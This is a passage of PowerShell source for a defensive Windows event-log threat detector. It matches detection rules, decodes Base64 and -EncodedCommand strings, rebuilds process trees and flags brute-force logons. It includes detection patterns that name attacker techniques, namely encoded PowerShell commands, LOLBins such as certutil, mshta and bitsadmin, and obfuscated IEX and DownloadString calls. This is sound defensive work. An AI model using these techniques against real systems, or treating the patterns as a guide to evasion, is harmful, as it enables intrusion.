# =====================================================
# ThreatDetector.ps1 - Industry-Grade Local-First Security Engine (v1.5.0)
# Inspired by Hayabusa, Zircolite Viewer, Velociraptor & Elastic Security:
# - External Sigma-compatible Rule Engine (rules/*.json) + Allowlist + Triage Workflow
# - Auto Base64 / PowerShell -EncodedCommand Decoder
# - MITRE ATT&CK Kill-Chain Heatmap Matrix
# - Parent-Child Process Tree Reconstruction (Event 4688 / Sysmon 1)
# - 1-Click Entity Profiles & Rarity Stacking (Users, IPs, Processes, Services)
# - Live Windows + Offline .evtx File/Folder Scanner + Built-in Demo Attack Scenario
# - Live Host Persistence Snapshot (Run Keys, Services, Scheduled Tasks, Admins)
# - Self-Contained Interactive Offline HTML Security Report + Discord/Telegram Alerting
# =====================================================
[Diagnostics.CodeAnalysis.SuppressMessageAttribute('PSUseShouldProcessForStateChangingFunctions', '')]
[Diagnostics.CodeAnalysis.SuppressMessageAttribute('PSUseSingularNouns', '')]
param()

function global:Get-WinLogRulesDirectory {
    param([string]$RepoRoot = "")
    if (-not [string]::IsNullOrWhiteSpace($RepoRoot)) {
        return (Join-Path $RepoRoot "rules")
    }
    return (Join-Path (Resolve-Path (Join-Path $PSScriptRoot "..\..")).Path "rules")
}

function global:Get-WinLogDisabledRuleIds {
    param([string]$DataDir = "")
    if ([string]::IsNullOrWhiteSpace($DataDir)) { return @() }
    $file = Join-Path $DataDir "rules_disabled.json"
    if (-not (Test-Path -LiteralPath $file -PathType Leaf)) { return @() }
    try {
        $obj = Get-Content -LiteralPath $file -Raw -Encoding UTF8 | ConvertFrom-Json
        return @($obj | ForEach-Object { [string]$_ })
    }
    catch { return @() }
}

function global:Save-WinLogDisabledRuleIds {
    param([string]$DataDir, [string[]]$DisabledIds)
    if ([string]::IsNullOrWhiteSpace($DataDir)) { return }
    if (-not (Test-Path -LiteralPath $DataDir)) { New-Item -Path $DataDir -ItemType Directory -Force | Out-Null }
    $file = Join-Path $DataDir "rules_disabled.json"
    $unique = @($DisabledIds | Where-Object { -not [string]::IsNullOrWhiteSpace($_) } | Select-Object -Unique)
    $json = ConvertTo-Json -InputObject @($unique) -Depth 3
    if ($unique.Count -eq 0) { $json = "[]" }
    elseif ($unique.Count -eq 1) { $json = "[`"$(($unique[0]) -replace '"','\"')`"]" }
    [System.IO.File]::WriteAllText($file, $json, [System.Text.UTF8Encoding]::new($false))
}

function global:Import-WinLogDetectionRules {
    param(
        [string]$RulesDir = "",
        [string]$DataDir = ""
    )
    if ([string]::IsNullOrWhiteSpace($RulesDir)) { $RulesDir = Get-WinLogRulesDirectory }
    $disabled = Get-WinLogDisabledRuleIds -DataDir $DataDir
    $rules = [System.Collections.Generic.List[object]]::new()

    if (Test-Path -LiteralPath $RulesDir) {
        $files = @(Get-ChildItem -Path $RulesDir -Filter "*.json" -ErrorAction SilentlyContinue | Sort-Object Name)
        foreach ($f in $files) {
            try {
                $parsed = Get-Content -LiteralPath $f.FullName -Raw -Encoding UTF8 | ConvertFrom-Json
                foreach ($r in @($parsed)) {
                    if ($null -eq $r -or [string]::IsNullOrWhiteSpace([string]$r.id)) { continue }
                    $isEnabled = -not ($disabled -contains [string]$r.id)
                    $r | Add-Member -NotePropertyName "enabled" -NotePropertyValue $isEnabled -Force
                    $r | Add-Member -NotePropertyName "sourceFile" -NotePropertyValue $f.Name -Force
                    $rules.Add($r)
                }
            }
            catch {
                Write-Verbose "Failed to load rule file '$($f.FullName)': $($_.Exception.Message)"
            }
        }
    }
    return $rules.ToArray()
}

function global:Get-WinLogAllowlist {
    param([string]$DataDir = "")
    if ([string]::IsNullOrWhiteSpace($DataDir)) { return @() }
    $file = Join-Path $DataDir "allowlist.json"
    if (-not (Test-Path -LiteralPath $file -PathType Leaf)) { return @() }
    try {
        $obj = Get-Content -LiteralPath $file -Raw -Encoding UTF8 | ConvertFrom-Json
        return @($obj)
    }
    catch { return @() }
}

function global:Save-WinLogAllowlist {
    param([string]$DataDir, [array]$Entries)
    if ([string]::IsNullOrWhiteSpace($DataDir)) { return }
    if (-not (Test-Path -LiteralPath $DataDir)) { New-Item -Path $DataDir -ItemType Directory -Force | Out-Null }
    $file = Join-Path $DataDir "allowlist.json"
    $arr = @($Entries)
    $json = if ($arr.Count -eq 0) { "[]" } else { ConvertTo-Json -InputObject $arr -Depth 5 }
    if ($arr.Count -eq 1 -and -not $json.TrimStart().StartsWith('[')) { $json = "[$json]" }
    [System.IO.File]::WriteAllText($file, $json, [System.Text.UTF8Encoding]::new($false))
}

function global:Get-WinLogTriageStates {
    param([string]$DataDir = "")
    $map = @{}
    if ([string]::IsNullOrWhiteSpace($DataDir)) { return $map }
    $file = Join-Path $DataDir "triage_states.json"
    if (-not (Test-Path -LiteralPath $file -PathType Leaf)) { return $map }
    try {
        $obj = Get-Content -LiteralPath $file -Raw -Encoding UTF8 | ConvertFrom-Json
        foreach ($p in $obj.PSObject.Properties) { $map[$p.Name] = [string]$p.Value }
    }
    catch { Write-Verbose $_.Exception.Message }
    return $map
}

function global:Set-WinLogFindingState {
    param([string]$DataDir, [string]$Fingerprint, [string]$Status)
    if ([string]::IsNullOrWhiteSpace($DataDir) -or [string]::IsNullOrWhiteSpace($Fingerprint)) { return }
    if (-not (Test-Path -LiteralPath $DataDir)) { New-Item -Path $DataDir -ItemType Directory -Force | Out-Null }
    $map = Get-WinLogTriageStates -DataDir $DataDir
    $map[$Fingerprint] = $Status
    $file = Join-Path $DataDir "triage_states.json"
    [System.IO.File]::WriteAllText($file, ($map | ConvertTo-Json -Depth 3), [System.Text.UTF8Encoding]::new($false))
}

# ---- Auto Base64 / EncodedCommand Decoder (Zircolite-inspired) ----
function global:Expand-WinLogEncodedCommand {
    param([string]$Text)
    if ([string]::IsNullOrWhiteSpace($Text)) { return $null }

    # Pattern 1: PowerShell -e / -en / -enc / -enco / -encoded / -ec / -EncodedCommand (dash or slash)
    $m1 = [regex]::Match($Text, '(?i)[-/]e(?:n(?:c(?:o(?:d(?:e(?:d(?:c(?:o(?:m(?:m(?:a(?:n(?:d)?)?)?)?)?)?)?)?)?)?)?)?|c)?\s+["'']?([A-Za-z0-9+/=]{16,})["'']?')
    if ($m1.Success) {
        $b64 = $m1.Groups[1].Value
        try {
            $raw = [Convert]::FromBase64String($b64)
            # PowerShell -EncodedCommand uses UTF-16LE (Unicode)
            $decoded = [System.Text.Encoding]::Unicode.GetString($raw).Trim([char]0).Trim()
            if ($decoded -match '[\x20-\x7E]{4,}') {
                return $decoded
            }
            $decodedUtf8 = [System.Text.Encoding]::UTF8.GetString($raw).Trim([char]0).Trim()
            if ($decodedUtf8 -match '[\x20-\x7E]{4,}') {
                return $decodedUtf8
            }
        }
        catch { Write-Verbose $_.Exception.Message }
    }

    # Pattern 2: FromBase64String('...')
    $m2 = [regex]::Match($Text, '(?i)FromBase64String\s*\(\s*["'']([A-Za-z0-9+/=]{12,})["'']\s*\)')
    if ($m2.Success) {
        $b64 = $m2.Groups[1].Value
        try {
            $raw = [Convert]::FromBase64String($b64)
            $u8 = [System.Text.Encoding]::UTF8.GetString($raw).Trim([char]0).Trim()
            if ($u8 -match '[\x20-\x7E]{4,}') { return $u8 }
            $u16 = [System.Text.Encoding]::Unicode.GetString($raw).Trim([char]0).Trim()
            if ($u16 -match '[\x20-\x7E]{4,}') { return $u16 }
        }
        catch { Write-Verbose $_.Exception.Message }
    }

    return $null
}

function global:Get-WinLogEventFriendlyTitle {
    param([int]$EventId, [string]$Channel = "")
    switch ($EventId) {
        1    { return "Sysmon: Tạo tiến trình mới (Process Create)" }
        3    { return "Sysmon: Kết nối mạng (Network Connection)" }
        8    { return "Sysmon: Tiêm luồng từ xa (CreateRemoteThread)" }
        104  { return "Xóa nhật ký System Event Log" }
        106  { return "Đăng ký Scheduled Task mới" }
        1100 { return "Dịch vụ Event Log bị tắt" }
        1102 { return "Xóa nhật ký kiểm toán Security (Audit Log Cleared)" }
        4103 { return "Thực thi lệnh / Module PowerShell" }
        4104 { return "Khối mã PowerShell (Script Block)" }
        4624 { return "Đăng nhập thành công (Logon Success)" }
        4625 { return "Đăng nhập thất bại / Sai mật khẩu (Logon Failure)" }
        4634 { return "Đăng xuất phiên (Logoff)" }
        4647 { return "Người dùng chủ động đăng xuất" }
        4648 { return "Đăng nhập chỉ định tài khoản khác (RunAs)" }
        4672 { return "Gán đặc quyền quản trị cao (Special Privileges)" }
        4688 { return "Khởi chạy tiến trình mới (Process Created)" }
        4697 { return "Cài đặt Windows Service (Security)" }
        4698 { return "Tạo tác vụ định kỳ mới (Scheduled Task)" }
        4720 { return "Tạo tài khoản người dùng mới" }
        4726 { return "Xóa tài khoản người dùng" }
        4732 { return "Thêm thành viên vào nhóm bảo mật cục bộ" }
        4740 { return "Khóa tài khoản do nhập sai mật khẩu" }
        4946 { return "Thêm quy tắc Windows Firewall" }
        4947 { return "Sửa quy tắc Windows Firewall" }
        5001 { return "Tắt bảo vệ thời gian thực Windows Defender" }
        6005 { return "Dịch vụ Event Log khởi động" }
        6006 { return "Dịch vụ Event Log dừng bình thường" }
        6008 { return "Tắt máy đột ngột / Mất điện" }
        7045 { return "Cài đặt Windows Service mới" }
        default {
            if ($Channel) { return "Sự kiện $EventId ($Channel)" }
            return "Sự kiện $EventId"
        }
    }
}

function global:Get-EventDataField {
    param($EventData, [string]$Key, [string]$Default = "")
    if ($null -eq $EventData) { return $Default }
    if ($EventData -is [System.Collections.IDictionary]) {
        if ($EventData.Contains($Key) -and $null -ne $EventData[$Key]) { return [string]$EventData[$Key] }
        return $Default
    }
    $p = $EventData.PSObject.Properties[$Key]
    if ($null -ne $p -and $null -ne $p.Value) { return [string]$p.Value }
    return $Default
}

function global:Format-WinLogEventSummary {
    param([Parameter(Mandatory)]$EventObj)
    $ed = $EventObj.EventData
    $eid = [int]$EventObj.EventId
    switch ($eid) {
        4624 {
            $u = Get-EventDataField $ed "TargetUserName" "?"
            $lt = Get-EventDataField $ed "LogonType" "?"
            $ip = Get-EventDataField $ed "IpAddress" "-"
            return "User: $u · LogonType: $lt · IP: $ip"
        }
        4625 {
            $u = Get-EventDataField $ed "TargetUserName" "?"
            $ip = Get-EventDataField $ed "IpAddress" "-"
            return "Đăng nhập sai — User: $u · IP: $ip"
        }
        4648 {
            $u = Get-EventDataField $ed "TargetUserName" "?"
            $by = Get-EventDataField $ed "SubjectUserName" "?"
            return "$by dùng tài khoản $u"
        }
        { $_ -in @(4688, 1) } {
            $p = Get-EventDataField $ed "NewProcessName" (Get-EventDataField $ed "Image" "?")
            $par = Get-EventDataField $ed "ParentProcessName" (Get-EventDataField $ed "ParentImage" "")
            $cmd = Get-EventDataField $ed "CommandLine" ""
            $leaf = if ($p) { Split-Path -Path $p -Leaf } else { "?" }
            $parLeaf = if ($par) { "$(Split-Path -Path $par -Leaf) -> " } else { "" }
            $short = if ($cmd.Length -gt 100) { $cmd.Substring(0, 100) + "..." } else { $cmd }
            return "${parLeaf}${leaf} $(if($short){"| $short"})"
        }
        4720 {
            $u = Get-EventDataField $ed "TargetUserName" "?"
            $by = Get-EventDataField $ed "SubjectUserName" "?"
            return "Tạo tài khoản '$u' bởi '$by'"
        }
        4732 {
            $m = Get-EventDataField $ed "MemberName" ""
            if ([string]::IsNullOrWhiteSpace($m) -or $m -eq "-") { $m = Get-EventDataField $ed "MemberSid" "?" }
            $g = Get-EventDataField $ed "TargetUserName" "?"
            $by = Get-EventDataField $ed "SubjectUserName" "?"
            return "Thêm '$m' vào nhóm '$g' bởi '$by'"
        }
        1102 {
            $by = Get-EventDataField $ed "SubjectUserName" "?"
            return "NHẬT KÝ SECURITY ĐÃ BỊ XÓA bởi '$by'"
        }
        { $_ -in @(7045, 4697) } {
            $svc = Get-EventDataField $ed "ServiceName" "?"
            $img = Get-EventDataField $ed "ImagePath" (Get-EventDataField $ed "ServiceFileName" "")
            if ($img.Length -gt 95) { $img = $img.Substring(0, 95) + "..." }
            return "Service: $svc · Path: $img"
        }
        { $_ -in @(4698, 106) } {
            $tn = Get-EventDataField $ed "TaskName" "?"
            $by = Get-EventDataField $ed "SubjectUserName" (Get-EventDataField $ed "UserContext" "?")
            return "Task '$tn' bởi '$by'"
        }
        4104 {
            $sb = (Get-EventDataField $ed "ScriptBlockText" "") -replace '\s+', ' '
            if ($sb.Length -gt 120) { $sb = $sb.Substring(0, 120) + "..." }
            return "PowerShell: $sb"
        }
        default {
            if ($ed) {
                $pairs = [System.Collections.Generic.List[string]]::new()
                if ($ed -is [System.Collections.IDictionary]) {
                    foreach ($k in ($ed.Keys | Select-Object -First 3)) {
                        $val = ([string]$ed[$k]) -replace '\s+', ' '
                        if ($val.Length -gt 55) { $val = $val.Substring(0, 55) + "..." }
                        $pairs.Add("${k}=${val}")
                    }
                }
                else {
                    foreach ($pr in ($ed.PSObject.Properties | Select-Object -First 3)) {
                        $val = ([string]$pr.Value) -replace '\s+', ' '
                        if ($val.Length -gt 55) { $val = $val.Substring(0, 55) + "..." }
                        $pairs.Add("$($pr.Name)=${val}")
                    }
                }
                if ($pairs.Count -gt 0) { return ($pairs -join " · ") }
            }
            return (Get-WinLogEventFriendlyTitle -EventId $eid -Channel $EventObj.Channel)
        }
    }
}

function global:Test-WinLogRuleMatch {
    param($Rule, $EventObj)
    if ($Rule.enabled -eq $false) { return $false }

    $eid = [int]$EventObj.EventId
    if (-not (@($Rule.eventIds) -contains $eid)) { return $false }

    $rCh = [string]$Rule.channel
    if ($rCh -and $rCh -ne "*" -and ([string]$EventObj.Channel) -ne $rCh) { return $false }

    $ed = $EventObj.EventData

    # Prevent self-detection & Windows built-in CDXML proxy false positives on Event 4104
    # (Anchored strictly to script Path, built-in Microsoft.PowerShell.Cmdletization CDXML proxy,
    # or exact function declarations — NEVER bypassed by attacker '# WinLogCollector' comments!)
    if ($eid -eq 4104) {
        $sbPath = (Get-EventDataField $ed "Path" "").Trim()
        if (-not [string]::IsNullOrWhiteSpace($sbPath)) {
            $repoRoot = try { (Resolve-Path (Join-Path $PSScriptRoot "..\..")).Path } catch { "" }
            $normPath = $sbPath.Replace('/', '\')
            if (($repoRoot -and $normPath.StartsWith($repoRoot + '\', [System.StringComparison]::OrdinalIgnoreCase)) -or
                ($normPath -match '(?i)(winlogcollector\\(src\\|tests\\|Main\.ps1$|setup-elk\.ps1$)|\\(src\\Core\\ThreatDetector\.ps1|tests\\Unit\\ThreatDetector\.Tests\.ps1)$)')) {
                return $false
            }
        }
        $sbText = Get-EventDataField $ed "ScriptBlockText" ""
        # Exclude Windows built-in Defender/NetSecurity CDXML auto-generated cmdlet proxies
        if ($sbText -match 'Microsoft\.PowerShell\.Cmdletization\.MethodParameter|\$__cmdletization_') {
            return $false
        }
        # Exclude WinLogCollector's own function definitions & Pester unit test blocks logged without Path
        if ($sbText -match '(?m)^\s*function\s+global:(Invoke-WinLog|Get-WinLog|New-WinLog|Expand-WinLog|Test-WinLog|Export-WinLog)[A-Za-z]+\s*\{' -or
            ($sbText -match 'Invoke-WinLogThreatAnalysis' -and $sbText -match 'Assert-Equal')) {
            return $false
        }
    }

    $hasRegex = (-not [string]::IsNullOrWhiteSpace([string]$Rule.regex))
    if ($hasRegex) {
        $fields = @($Rule.matchFields)
        if ($fields.Count -eq 0) { return $false }
        $matchedAny = $false
        $matchedValue = ""
        foreach ($fn in $fields) {
            $v = Get-EventDataField $ed ([string]$fn) ""
            if ([string]::IsNullOrWhiteSpace($v)) { continue }
            # Normalize PowerShell backtick obfuscation (e.g. I`EX / Down`loadString) for script/command events
            $vNorm = if ($eid -in @(4104, 4688, 1)) { $v -replace '`', '' } else { $v }
            if (($v -match [string]$Rule.regex) -or ($vNorm -match [string]$Rule.regex)) {
                $matchedAny = $true
                $matchedValue = $v
                break
            }
        }
        if (-not $matchedAny) { return $false }
        # For WLC-011, never let generic filename exclusions (update/setup/chrome) bypass C:\Users\Public\
        $skipExclude = ($Rule.id -eq "WLC-011" -and $matchedValue -match '(?i)\\users\\public\\')
        if (-not $skipExclude -and $Rule.excludeRegex -and ($matchedValue -match [string]$Rule.excludeRegex)) { return $false }
    }

    $secFields = @()
    if ($Rule.PSObject.Properties['secondaryFields'] -and $Rule.secondaryFields) {
        $secFields = @($Rule.secondaryFields)
    }
    elseif ($Rule.PSObject.Properties['secondaryField'] -and $Rule.secondaryField) {
        $secFields = @([string]$Rule.secondaryField)
    }
    if ($secFields.Count -gt 0 -and $Rule.secondaryRegex) {
        $secMatched = $false
        foreach ($sfn in $secFields) {
            $sv = Get-EventDataField $ed ([string]$sfn) ""
            if (-not [string]::IsNullOrWhiteSpace($sv) -and ($sv -match [string]$Rule.secondaryRegex)) {
                $secMatched = $true
                break
            }
        }
        if (-not $secMatched) { return $false }
    }

    return $true
}

function global:Invoke-WinLogThreatAnalysis {
    param(
        [Parameter(Mandatory)][AllowEmptyCollection()][array]$Events,
        [int]$BruteForceThreshold = 5,
        [int]$HoursWindow = 24,
        [string]$RulesDir = "",
        [string]$DataDir = "",
        [string]$SourceLabel = "Live Windows"
    )

    $rules = Import-WinLogDetectionRules -RulesDir $RulesDir -DataDir $DataDir
    $allowlist = Get-WinLogAllowlist -DataDir $DataDir
    $triageStates = Get-WinLogTriageStates -DataDir $DataDir

    $findings = [System.Collections.Generic.List[object]]::new()
    $timelineMap = @{}
    $channelCounts = @{}
    $logonOk = 0
    $logonFail = 0
    $failedGroups = @{}
    $ruleHitCounts = @{}

    # Entity tracking (Users, IPs, Processes, Services) & Process Tree
    $entityUsers = @{}
    $entityIps = @{}
    $entityProcs = @{}
    $entitySvcs = @{}
    $eventIdFreq = @{}
    $procTreeNodes = [System.Collections.Generic.List[object]]::new()

    function Add-EntityStat($Map, [string]$Key, [bool]$IsAlert, [string]$RuleId) {
        if ([string]::IsNullOrWhiteSpace($Key) -or $Key -in @("-", "?", "Unknown")) { return }
        if (-not $Map.ContainsKey($Key)) {
            $Map[$Key] = @{ Name = $Key; Count = 0; Alerts = 0; Rules = [System.Collections.Generic.List[string]]::new() }
        }
        $Map[$Key].Count++
        if ($IsAlert) {
            $Map[$Key].Alerts++
            if ($RuleId -and -not $Map[$Key].Rules.Contains($RuleId)) { $Map[$Key].Rules.Add($RuleId) }
        }
    }

    $sevOrder = @{ Critical = 4; High = 3; Medium = 2; Low = 1; Info = 0 }
    $enrichedEvents = [System.Collections.Generic.List[object]]::new()

    foreach ($ev in $Events) {
        if ($null -eq $ev) { continue }
        $eid = [int]$ev.EventId
        $ch = [string]$ev.Channel
        $ed = $ev.EventData

        if (-not $channelCounts.ContainsKey($ch)) { $channelCounts[$ch] = 0 }
        $channelCounts[$ch]++
        $eidKey = "$eid"
        if (-not $eventIdFreq.ContainsKey($eidKey)) { $eventIdFreq[$eidKey] = @{ Name = "$eid ($(Get-WinLogEventFriendlyTitle -EventId $eid -Channel $ch))"; Count = 0 } }
        $eventIdFreq[$eidKey].Count++

        $hourKey = "Unknown"
        $localDt = $null
        if ($ev.TimeCreatedUtc) {
            try {
                $localDt = [DateTime]::Parse([string]$ev.TimeCreatedUtc, [System.Globalization.CultureInfo]::InvariantCulture, [System.Globalization.DateTimeStyles]::RoundtripKind).ToLocalTime()
                $hourKey = $localDt.ToString("MM-dd HH:00")
            }
            catch { $hourKey = "Unknown" }
        }
        if (-not $timelineMap.ContainsKey($hourKey)) { $timelineMap[$hourKey] = @{ Total = 0; Alerts = 0 } }
        $timelineMap[$hourKey].Total++

        if ($eid -eq 4624) { $logonOk++ }
        elseif ($eid -eq 4625) {
            $logonFail++
            $u4625 = Get-EventDataField $ed "TargetUserName" "Unknown"
            $ip4625 = Get-EventDataField $ed "IpAddress" "Local"
            if ([string]::IsNullOrWhiteSpace($ip4625) -or $ip4625 -eq "-") { $ip4625 = "Local" }
            $gk = "${u4625}@${ip4625}"
            if (-not $failedGroups.ContainsKey($gk)) {
                $failedGroups[$gk] = @{ User = $u4625; Ip = $ip4625; Count = 0; LastUtc = $ev.TimeCreatedUtc; HourKey = $hourKey }
            }
            $failedGroups[$gk].Count++
            $failedGroups[$gk].LastUtc = $ev.TimeCreatedUtc
        }

        # Extract entities on this event
        $evUser = Get-EventDataField $ed "TargetUserName" (Get-EventDataField $ed "SubjectUserName" (Get-EventDataField $ed "User" ""))
        $evActor = Get-EventDataField $ed "SubjectUserName" ""
        $evIp = Get-EventDataField $ed "IpAddress" (Get-EventDataField $ed "DestinationIp" "")
        $evProc = Get-EventDataField $ed "NewProcessName" (Get-EventDataField $ed "Image" "")
        $evParent = Get-EventDataField $ed "ParentProcessName" (Get-EventDataField $ed "ParentImage" "")
        $evCmd = Get-EventDataField $ed "CommandLine" (Get-EventDataField $ed "ScriptBlockText" "")
        $evSvc = Get-EventDataField $ed "ServiceName" ""
        $decodedCmd = Expand-WinLogEncodedCommand -Text $evCmd

        # Evaluate Sigma-compatible rules
        $evSeverity = "Info"
        $matchedRuleForEv = $null
        $wlc012Matched = $false
        foreach ($rule in $rules) {
            if (Test-WinLogRuleMatch -Rule $rule -EventObj $ev) {
                # Prevent WLC-013 (generic service) from duplicating WLC-012 (suspicious service) on the same event (even if WLC-012 was allowlisted)
                if ($rule.id -eq "WLC-013" -and $wlc012Matched) { continue }
                if ($rule.id -eq "WLC-012") { $wlc012Matched = $true }

                $summaryTxt = Format-WinLogEventSummary -EventObj $ev
                $evidenceTxt = if ($evCmd) {
                    $cShort = ($evCmd -replace '\s+', ' ').Trim()
                    if ($cShort.Length -gt 240) { $cShort.Substring(0, 240) + "..." } else { $cShort }
                }
                else { $summaryTxt }

                # Check Allowlist suppression
                $isSuppressed = $false
                foreach ($al in $allowlist) {
                    if ($al.ruleId -and $al.ruleId -ne $rule.id -and $al.ruleId -ne "*") { continue }
                    if ($al.contains -and ($evidenceTxt -like "*$($al.contains)*" -or $summaryTxt -like "*$($al.contains)*")) {
                        $isSuppressed = $true
                        break
                    }
                }
                if ($isSuppressed) { continue }

                # Cap noisy identical rule hits at 15 cards per scan
                $rk = [string]$rule.id
                if (-not $ruleHitCounts.ContainsKey($rk)) { $ruleHitCounts[$rk] = 0 }
                $ruleHitCounts[$rk]++

                $rSev = [string]$rule.level
                if ($sevOrder[$rSev] -gt $sevOrder[$evSeverity]) {
                    $evSeverity = $rSev
                    $matchedRuleForEv = $rk
                }

                if ($ruleHitCounts[$rk] -le 15) {
                    $timelineMap[$hourKey].Alerts++
                    $fp = "${rk}|$($ev.RecordId)|$eid"
                    $stVal = if ($triageStates.ContainsKey($fp)) { $triageStates[$fp] } else { "Open" }

                    $entityChips = [System.Collections.Generic.List[object]]::new()
                    if ($evUser -and $evUser -ne "-") { $entityChips.Add(@{ Type = "User"; Value = $evUser }) }
                    if ($evActor -and $evActor -ne "-" -and $evActor -ne $evUser) { $entityChips.Add(@{ Type = "User"; Value = $evActor }) }
                    if ($evIp -and $evIp -ne "-") { $entityChips.Add(@{ Type = "IP"; Value = $evIp }) }
                    if ($evProc) { $entityChips.Add(@{ Type = "Process"; Value = (Split-Path -Path $evProc -Leaf) }) }
                    if ($evSvc) { $entityChips.Add(@{ Type = "Service"; Value = $evSvc }) }

                    $findings.Add([pscustomobject]@{
                            Fingerprint    = $fp
                            RuleId         = $rk
                            Severity       = $rSev
                            Tactic         = [string]$rule.tactic
                            Mitre          = [string]$rule.technique
                            Title          = if ($rule.titleVi) { [string]$rule.titleVi } else { [string]$rule.title }
                            Description    = if ($rule.descriptionVi) { [string]$rule.descriptionVi } else { [string]$rule.title }
                            WhenNormal     = if ($rule.PSObject.Properties['whenNormalVi']) { [string]$rule.whenNormalVi } else { "" }
                            WhenDanger     = if ($rule.PSObject.Properties['whenDangerVi']) { [string]$rule.whenDangerVi } else { "" }
                            Evidence       = $evidenceTxt
                            DecodedCommand = $decodedCmd
                            Remediation    = [string]$rule.remediationVi
                            TimeUtc        = $ev.TimeCreatedUtc
                            TimeLocal      = if ($localDt) { $localDt.ToString("yyyy-MM-dd HH:mm:ss") } else { [string]$ev.TimeCreatedUtc }
                            Count          = 1
                            EventId        = $eid
                            Channel        = $ch
                            Status         = $stVal
                            Entities       = $entityChips.ToArray()
                        })
                }
            }
        }

        $isAlertEv = ($evSeverity -ne "Info")
        Add-EntityStat $entityUsers $evUser $isAlertEv $matchedRuleForEv
        if ($evActor -and $evActor -ne $evUser) { Add-EntityStat $entityUsers $evActor $isAlertEv $matchedRuleForEv }
        Add-EntityStat $entityIps $evIp $isAlertEv $matchedRuleForEv
        if ($evProc) { Add-EntityStat $entityProcs (Split-Path -Path $evProc -Leaf) $isAlertEv $matchedRuleForEv }
        Add-EntityStat $entitySvcs $evSvc $isAlertEv $matchedRuleForEv

        # Collect Process Tree nodes (Event 4688 or Sysmon 1)
        if ($eid -in @(4688, 1) -and -not [string]::IsNullOrWhiteSpace($evProc)) {
            $procLeaf = Split-Path -Path $evProc -Leaf
            $parentLeaf = if ($evParent) { Split-Path -Path $evParent -Leaf } else { "System/Unknown" }
            $flags = [System.Collections.Generic.List[string]]::new()
            if ($evProc -match '(?i)(\\temp\\|\\appdata\\|\\users\\public\\)') { $flags.Add("High-Risk Path") }
            if ($decodedCmd) { $flags.Add("Base64 Encoded") }
            if ($parentLeaf -match '(?i)^(winword|excel|powerpnt|outlook|acrord32)\.exe$' -and $procLeaf -match '(?i)^(cmd|powershell|pwsh|wscript|mshta)\.exe$') { $flags.Add("Office->Shell") }
            if ($procLeaf -match '(?i)^(certutil|mshta|regsvr32|rundll32|bitsadmin|vssadmin)\.exe$') { $flags.Add("LOLBin") }

            $procTreeNodes.Add([pscustomobject]@{
                    RecordId       = $ev.RecordId
                    TimeLocal      = if ($localDt) { $localDt.ToString("HH:mm:ss") } else { "" }
                    ProcessName    = $procLeaf
                    FullPath       = $evProc
                    ParentName     = $parentLeaf
                    ParentPath     = $evParent
                    User           = $evUser
                    CommandLine    = $evCmd
                    DecodedCommand = $decodedCmd
                    Severity       = $evSeverity
                    Flags          = $flags.ToArray()
                })
        }

        $enrichedEvents.Add([pscustomobject]@{
                RecordId       = $ev.RecordId
                TimeCreatedUtc = $ev.TimeCreatedUtc
                TimeLocal      = if ($localDt) { $localDt.ToString("yyyy-MM-dd HH:mm:ss") } else { [string]$ev.TimeCreatedUtc }
                Channel        = $ch
                EventId        = $eid
                Title          = Get-WinLogEventFriendlyTitle -EventId $eid -Channel $ch
                Severity       = $evSeverity
                Level          = if ($ev.LevelDisplayName) { $ev.LevelDisplayName } else { [string]$ev.Level }
                Provider       = $ev.ProviderName
                Computer       = $ev.Computer
                Summary        = Format-WinLogEventSummary -EventObj $ev
                DecodedCommand = $decodedCmd
                User           = $evUser
                IpAddress      = $evIp
                ProcessName    = if ($evProc) { Split-Path -Path $evProc -Leaf } else { "" }
                EventData      = $ed
            })
    }

    # Dynamic Correlation Rule: Brute-Force (WLC-BF-001 & WLC-BF-LOW)
    foreach ($gk in $failedGroups.Keys) {
        $g = $failedGroups[$gk]
        $bfLocal = [string]$g.LastUtc
        if ($g.LastUtc) {
            try {
                $bfLocal = [DateTime]::Parse([string]$g.LastUtc, [System.Globalization.CultureInfo]::InvariantCulture, [System.Globalization.DateTimeStyles]::RoundtripKind).ToLocalTime().ToString("yyyy-MM-dd HH:mm:ss")
            }
            catch { $bfLocal = [string]$g.LastUtc }
        }
        $bfRuleId = if ($g.Count -ge $BruteForceThreshold) { "WLC-BF-001" } else { "WLC-BF-LOW" }
        $bfEvText = "TargetUser: $($g.User) | SourceIP: $($g.Ip) | FailedAttempts: $($g.Count)"

        # Check Allowlist suppression for brute-force findings too
        $bfSuppressed = $false
        foreach ($al in $allowlist) {
            if ($al.ruleId -and $al.ruleId -ne $bfRuleId -and $al.ruleId -ne "*") { continue }
            if ($al.contains -and $bfEvText -like "*$($al.contains)*") { $bfSuppressed = $true; break }
        }
        if ($bfSuppressed) { continue }

        if ($g.Count -ge $BruteForceThreshold) {
            $fpBf = "WLC-BF-001|$($g.User)|$($g.Ip)"
            $stBf = if ($triageStates.ContainsKey($fpBf)) { $triageStates[$fpBf] } else { "Open" }
            if ($timelineMap.ContainsKey($g.HourKey)) { $timelineMap[$g.HourKey].Alerts += $g.Count }
            Add-EntityStat $entityUsers $g.User $true "WLC-BF-001"
            Add-EntityStat $entityIps $g.Ip $true "WLC-BF-001"
            $findings.Add([pscustomobject]@{
                    Fingerprint    = $fpBf
                    RuleId         = "WLC-BF-001"
                    Severity       = "High"
                    Tactic         = "Credential Access"
                    Mitre          = "T1110"
                    Title          = "Dấu hiệu dò mật khẩu / Brute-Force ($($g.Count) lần sai): $($g.User)"
                    Description    = "Tài khoản '$($g.User)' bị đăng nhập sai $($g.Count) lần liên tiếp từ nguồn '$($g.Ip)' trong $HoursWindow giờ (ngưỡng: $BruteForceThreshold)."
                    WhenNormal     = "Chỉ bình thường nếu chính bạn gõ nhầm mật khẩu nhiều lần hoặc có dịch vụ nội bộ đang dùng mật khẩu cũ sau khi bạn vừa đổi."
                    WhenDanger     = "Rất nguy hiểm nếu đến từ IP công cộng lạ hoặc nhắm vào tài khoản Administrator/Admin khi bạn không thao tác."
                    Evidence       = $bfEvText
                    DecodedCommand = $null
                    Remediation    = "Chặn IP '$($g.Ip)' trên Windows Firewall, kiểm tra Account Lockout Policy và đổi mật khẩu nếu nghi ngờ bị lộ."
                    TimeUtc        = $g.LastUtc
                    TimeLocal      = $bfLocal
                    Count          = $g.Count
                    EventId        = 4625
                    Channel        = "Security"
                    Status         = $stBf
                    Entities       = @(@{ Type = "User"; Value = $g.User }, @{ Type = "IP"; Value = $g.Ip })
                })
        }
        elseif ($g.Count -ge 1) {
            $fpLow = "WLC-BF-LOW|$($g.User)|$($g.Ip)"
            $stLow = if ($triageStates.ContainsKey($fpLow)) { $triageStates[$fpLow] } else { "Open" }
            $findings.Add([pscustomobject]@{
